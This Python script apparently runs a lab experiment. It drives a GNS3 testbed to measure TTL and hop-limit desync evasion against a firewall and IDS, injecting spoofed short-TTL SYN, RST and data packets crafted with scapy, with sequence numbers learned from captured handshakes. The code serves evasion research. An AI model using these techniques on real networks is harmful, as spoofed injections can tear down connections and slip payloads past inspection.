#!/usr/bin/env python3
# phantom-sweep.py - extended TTL/hop-limit desync sweep.
#
# Runs on the GNS3 VM. Drives the lab via docker exec.
#
# VARIANTS:
#   syn  - phantom-open : a short-TTL SYN the FW tracks but the endpoint never sees.
#   rst  - phantom-close: inject a short-TTL RST into a live connection; the FW tears
#                         down its state while the real endpoint keeps the connection.
#   data - insertion    : inject a short-TTL data segment the FW/IDS accepts and
#                         reassembles, but the endpoint never receives (matters most
#                         once Suricata is inline).
#
# SOURCES (who injects):
#   ac   - AttackerC, injecting toward the Server (client side).
#   as   - AttackerS, injecting toward the Client (server side).
#   both - both attackers inject into the same live connection (coordinated).
#
# PROTOCOLS: v4 (IPv4 TTL) and v6 (IPv6 hop-limit).
#
# VERDICT (from captures, not sockets): for each injection we capture on the FW
# egress interface and on the destination endpoint.
#   passed_fw  = the crafted packet left the FW toward the endpoint.
#   reached    = the crafted packet arrived at the endpoint.
#   DESYNC     = passed_fw AND NOT reached  (FW acted on it; endpoint never got it).
#
# rst/data need valid TCP sequence numbers, so for those the harness first opens a
# real connection Client<->Server, learns the sequence numbers from the handshake
# capture, and crafts the injected packet in-window.

import argparse, csv, os, subprocess, sys, time, datetime

CLIENT = dict(v4="10.0.1.1", v6="fd00:1::1")
SERVER = dict(v4="10.0.4.2", v6="fd00:4::2")
DPORT = 80
CAP_SECONDS = 4
SETTLE = 1.0
DRAIN = 1.6
FIRE_COUNT = 3
FIRE_INTER = 0.25
HOLD = 7            # seconds the established connection is held open

# A "side" is one injection direction through the FW.
# server_side: AttackerC spoofs the Client, aims at the Server; dies at R2.
# client_side: AttackerS spoofs the Server, aims at the Client; dies at R1.
SERVER_SIDE = dict(label="Ac", attacker="AttackerC", from_="client", to="server",
                   fw_in="eth0", fw_out="eth1", endp_node="Server", endp_if="eth1",
                   endp_name="Server", die="R2")
CLIENT_SIDE = dict(label="As", attacker="AttackerS", from_="server", to="client",
                   fw_in="eth1", fw_out="eth0", endp_node="Client", endp_if="eth0",
                   endp_name="Client", die="R1")
SOURCES = {"ac": [SERVER_SIDE], "as": [CLIENT_SIDE], "both": [SERVER_SIDE, CLIENT_SIDE]}

NAMES = {}

def sh(args):
    p = subprocess.run(args, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True)
    return p.returncode, p.stdout

def sh_out(args):
    p = subprocess.run(args, stdout=subprocess.PIPE, stderr=subprocess.DEVNULL, text=True)
    return p.stdout

def resolve_names():
    rc, out = sh(["docker", "ps", "--format", "{{.Names}}"])
    for node in ["FW", "Client", "Server", "AttackerC", "AttackerS"]:
        m = next((l.strip() for l in out.splitlines() if f"GNS3.{node}." in l), None)
        if not m:
            sys.exit(f"ERROR: node '{node}' not running. Start all seven nodes (green) first.")
        NAMES[node] = m

def dexec(node, argv):
    return sh(["docker", "exec", NAMES[node]] + argv)

def dexec_bg(node, argv):
    return subprocess.Popen(["docker", "exec", NAMES[node]] + argv,
                            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)

def flush_fw():
    dexec("FW", ["conntrack", "-F"])

def ensure_v6_listener():
    # The Server's default http.server is IPv4-only, so give it a v6 listener on :80
    # (v6-only, so it does not clash with the v4 server) for v6 rst/data flows.
    script = ("import socket,threading\n"
              "s=socket.socket(socket.AF_INET6,socket.SOCK_STREAM)\n"
              "s.setsockopt(socket.IPPROTO_IPV6,socket.IPV6_V6ONLY,1)\n"
              "s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)\n"
              "try:\n s.bind(('::',80))\nexcept OSError:\n raise SystemExit\n"
              "s.listen(32)\n"
              "while True:\n"
              " c,_=s.accept(); threading.Thread(target=lambda c=c:(c.recv(64),None),daemon=True).start()\n")
    dexec_bg("Server", ["python3", "-c", script])
    time.sleep(0.5)

def start_capture(node, iface, tag, role):
    cpath = f"/tmp/{tag}_{role}.pcap"
    p = subprocess.Popen(
        ["docker", "exec", NAMES[node], "sh", "-c",
         f"timeout {CAP_SECONDS} tcpdump -i {iface} -n -U -w {cpath} tcp 2>/dev/null"],
        stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
    return dict(node=node, cpath=cpath, role=role, proc=p)

def tshark_count(node, cpath, dfilter):
    out = sh_out(["docker", "exec", NAMES[node], "tshark", "-r", cpath, "-Y", dfilter,
                  "-T", "fields", "-e", "frame.number"])
    return any(l.strip().isdigit() for l in out.splitlines())

def tshark_field(node, cpath, dfilter, field):
    out = sh_out(["docker", "exec", NAMES[node], "tshark", "-r", cpath, "-Y", dfilter,
                  "-T", "fields", "-e", field])
    for l in out.splitlines():
        if l.strip().isdigit():
            return int(l.strip())
    return None

def copy_out(cap, pcap_dir):
    hp = os.path.join(pcap_dir, os.path.basename(cap["cpath"]))
    dexec(cap["node"], ["chmod", "644", cap["cpath"]])
    sh(["docker", "cp", f'{NAMES[cap["node"]]}:{cap["cpath"]}', hp])
    dexec(cap["node"], ["rm", "-f", cap["cpath"]])
    return os.path.basename(hp)

def establish_flow(proto, sport, tag):
    # Open a real Client->Server:80 connection and hold it, capturing the handshake
    # on the FW ingress so we can read the two initial sequence numbers.
    cap = start_capture("FW", "eth0", tag, "handshake")
    time.sleep(SETTLE)
    af = "AF_INET" if proto == "v4" else "AF_INET6"
    connect = (f"import socket,time\n"
               f"s=socket.socket(socket.{af},socket.SOCK_STREAM)\n"
               f"s.setsockopt(socket.SOL_SOCKET,socket.SO_REUSEADDR,1)\n"
               f"s.bind(('',{sport}))\n"
               f"s.connect(('{SERVER[proto]}',{DPORT}))\n"
               f"time.sleep({HOLD})\n")
    hold = dexec_bg("Client", ["python3", "-c", connect])
    time.sleep(DRAIN)
    cap["proc"].wait()
    cseq0 = tshark_field("FW", cap["cpath"],
                         f"tcp.srcport=={sport} && tcp.flags.syn==1 && tcp.flags.ack==0", "tcp.seq_raw")
    sseq0 = tshark_field("FW", cap["cpath"],
                         f"tcp.dstport=={sport} && tcp.flags.syn==1 && tcp.flags.ack==1", "tcp.seq_raw")
    dexec("FW", ["rm", "-f", cap["cpath"]])
    if cseq0 is None or sseq0 is None:
        return None
    # client_next / server_next are the next in-window sequence numbers each side would use.
    return dict(hold=hold, sport=sport, client_next=(cseq0 + 1) & 0xffffffff,
                server_next=(sseq0 + 1) & 0xffffffff)

def build_scapy(variant, side, proto, ttl, sport, flow):
    # Returns (snippet, human_comment). Every packet is preceded by a one-line comment
    # in the form: From <Ac|As>, <VARIANT> packet testing <intent>; dies at <hop>.
    L3 = "IP" if proto == "v4" else "IPv6"
    ttlf = "ttl" if proto == "v4" else "hlim"
    if side["to"] == "server":
        src, dst = CLIENT[proto], SERVER[proto]
        l_sport, l_dport = (sport if variant == "syn" else flow["sport"]), DPORT
        seq = None if variant == "syn" else flow["client_next"]
        ack = None if variant != "data" else flow["server_next"]
    else:
        src, dst = SERVER[proto], CLIENT[proto]
        l_sport, l_dport = DPORT, (sport if variant == "syn" else flow["sport"])
        seq = None if variant == "syn" else flow["server_next"]
        ack = None if variant != "data" else flow["client_next"]

    if variant == "syn":
        intent = f"phantom-open (FW tracks a new connection the {side['endp_name']} never sees)"
        tcp = f"TCP(sport={l_sport},dport={l_dport},flags='S')"
    elif variant == "rst":
        intent = f"phantom-close (tears down FW state; the {side['endp_name']} keeps the connection)"
        tcp = f"TCP(sport={l_sport},dport={l_dport},flags='R',seq={seq})"
    else:
        intent = f"insertion (FW/IDS accepts a payload the {side['endp_name']} never receives)"
        tcp = (f"TCP(sport={l_sport},dport={l_dport},flags='PA',seq={seq},ack={ack})"
               f"/Raw(load='PHANTOM-INSERT')")

    comment = f"# From {side['label']}, {variant.upper()} packet testing {intent}; TTL={ttl}, dies at {side['die']}."
    pkt = f"{L3}(src='{src}',dst='{dst}',{ttlf}={ttl})/{tcp}"
    snippet = f"from scapy.all import *\n{comment}\nsend({pkt},count={FIRE_COUNT},inter={FIRE_INTER},verbose=0)"
    return snippet, comment

def match_filter(variant, side, sport, flow):
    port = sport if variant == "syn" else flow["sport"]
    if variant == "syn":
        return f"tcp.port=={port} && tcp.flags.syn==1 && tcp.flags.ack==0"
    if variant == "rst":
        return f"tcp.port=={port} && tcp.flags.reset==1"
    return f"tcp.port=={port} && tcp.len>0"

def run_injection(variant, side, proto, ttl, sport, flow, tag, pcap_dir):
    caps = [start_capture("FW", side["fw_out"], tag, "fw-out"),
            start_capture(side["endp_node"], side["endp_if"], tag, "endpoint")]
    time.sleep(SETTLE)
    snippet, comment = build_scapy(variant, side, proto, ttl, sport, flow)
    print("    " + comment)
    dexec(side["attacker"], ["python3", "-c", snippet])
    time.sleep(DRAIN)
    for c in caps:
        c["proc"].wait()
    dfilter = match_filter(variant, side, sport, flow)
    passed_fw = tshark_count("FW", caps[0]["cpath"], dfilter)
    reached = tshark_count(side["endp_node"], caps[1]["cpath"], dfilter)
    desync = passed_fw and not reached
    pcaps = {c["role"]: copy_out(c, pcap_dir) for c in caps}
    outcome = "DESYNC" if desync else ("reached" if reached else "stopped-at-FW")
    return dict(passed_fw=passed_fw, reached=reached, desync=desync, outcome=outcome,
                comment=comment, pcap_fw_out=pcaps["fw-out"], pcap_endpoint=pcaps["endpoint"])

def main():
    ap = argparse.ArgumentParser(description="Phantom lab extended TTL desync sweep")
    ap.add_argument("--variants", nargs="+", default=["syn", "rst", "data"],
                    choices=["syn", "rst", "data"])
    ap.add_argument("--sources", nargs="+", default=["ac", "as", "both"],
                    choices=["ac", "as", "both"])
    ap.add_argument("--protos", nargs="+", default=["v4", "v6"], choices=["v4", "v6"])
    ap.add_argument("--ttls", type=int, nargs="+", default=[2, 3, 4])
    args = ap.parse_args()

    resolve_names()
    if "v6" in args.protos and any(v in ("rst", "data") for v in args.variants):
        ensure_v6_listener()

    stamp = datetime.datetime.now(datetime.timezone.utc).strftime("%Y%m%d-%H%M%S")
    base = os.path.expanduser(f"~/phantom-results/{stamp}")
    pcap_dir = os.path.join(base, "pcaps")
    os.makedirs(pcap_dir, exist_ok=True)
    csv_path = os.path.join(base, "results.csv")

    cols = ["case", "variant", "source", "side", "proto", "ttl", "sport",
            "passed_fw", "reached_endpoint", "desync", "outcome",
            "comment", "pcap_fw_out", "pcap_endpoint"]
    rows = []
    case = 0
    sport = 41000
    print(f"Writing results to {base}\n")

    for variant in args.variants:
        for proto in args.protos:
            for source in args.sources:
                for ttl in args.ttls:
                    case += 1
                    print(f"[{case:03d}] {variant} {source} {proto} ttl{ttl}")
                    for side in SOURCES[source]:
                        sport += 1
                        tag = f"{case:03d}_{variant}_{source}_{side['label']}_{proto}_ttl{ttl}"
                        flow = None
                        if variant in ("rst", "data"):
                            flush_fw()
                            flow = establish_flow(proto, sport, tag)
                            if flow is None:
                                print(f"    [skip] could not establish {proto} flow for {side['label']}")
                                rows.append(dict(case=case, variant=variant, source=source,
                                                 side=side["label"], proto=proto, ttl=ttl, sport=sport,
                                                 passed_fw="", reached_endpoint="", desync="",
                                                 outcome="setup-failed", comment="", pcap_fw_out="", pcap_endpoint=""))
                                continue
                        else:
                            flush_fw()
                        r = run_injection(variant, side, proto, ttl, sport, flow, tag, pcap_dir)
                        if flow is not None:
                            try:
                                flow["hold"].terminate()
                            except Exception:
                                pass
                        print(f"        {side['label']}: passed_fw={r['passed_fw']} "
                              f"reached={r['reached']} -> {r['outcome']}")
                        rows.append(dict(case=case, variant=variant, source=source,
                                         side=side["label"], proto=proto, ttl=ttl, sport=sport,
                                         passed_fw=r["passed_fw"], reached_endpoint=r["reached"],
                                         desync=r["desync"], outcome=r["outcome"], comment=r["comment"],
                                         pcap_fw_out=r["pcap_fw_out"], pcap_endpoint=r["pcap_endpoint"]))

    with open(csv_path, "w", newline="") as fh:
        w = csv.DictWriter(fh, fieldnames=cols)
        w.writeheader()
        w.writerows(rows)
    n = sum(1 for r in rows if r["desync"] is True)
    print(f"\nDone. {len(rows)} injections, {n} desync. CSV: {csv_path}")
    print(f"pcaps: {pcap_dir}")

if __name__ == "__main__":
    main()
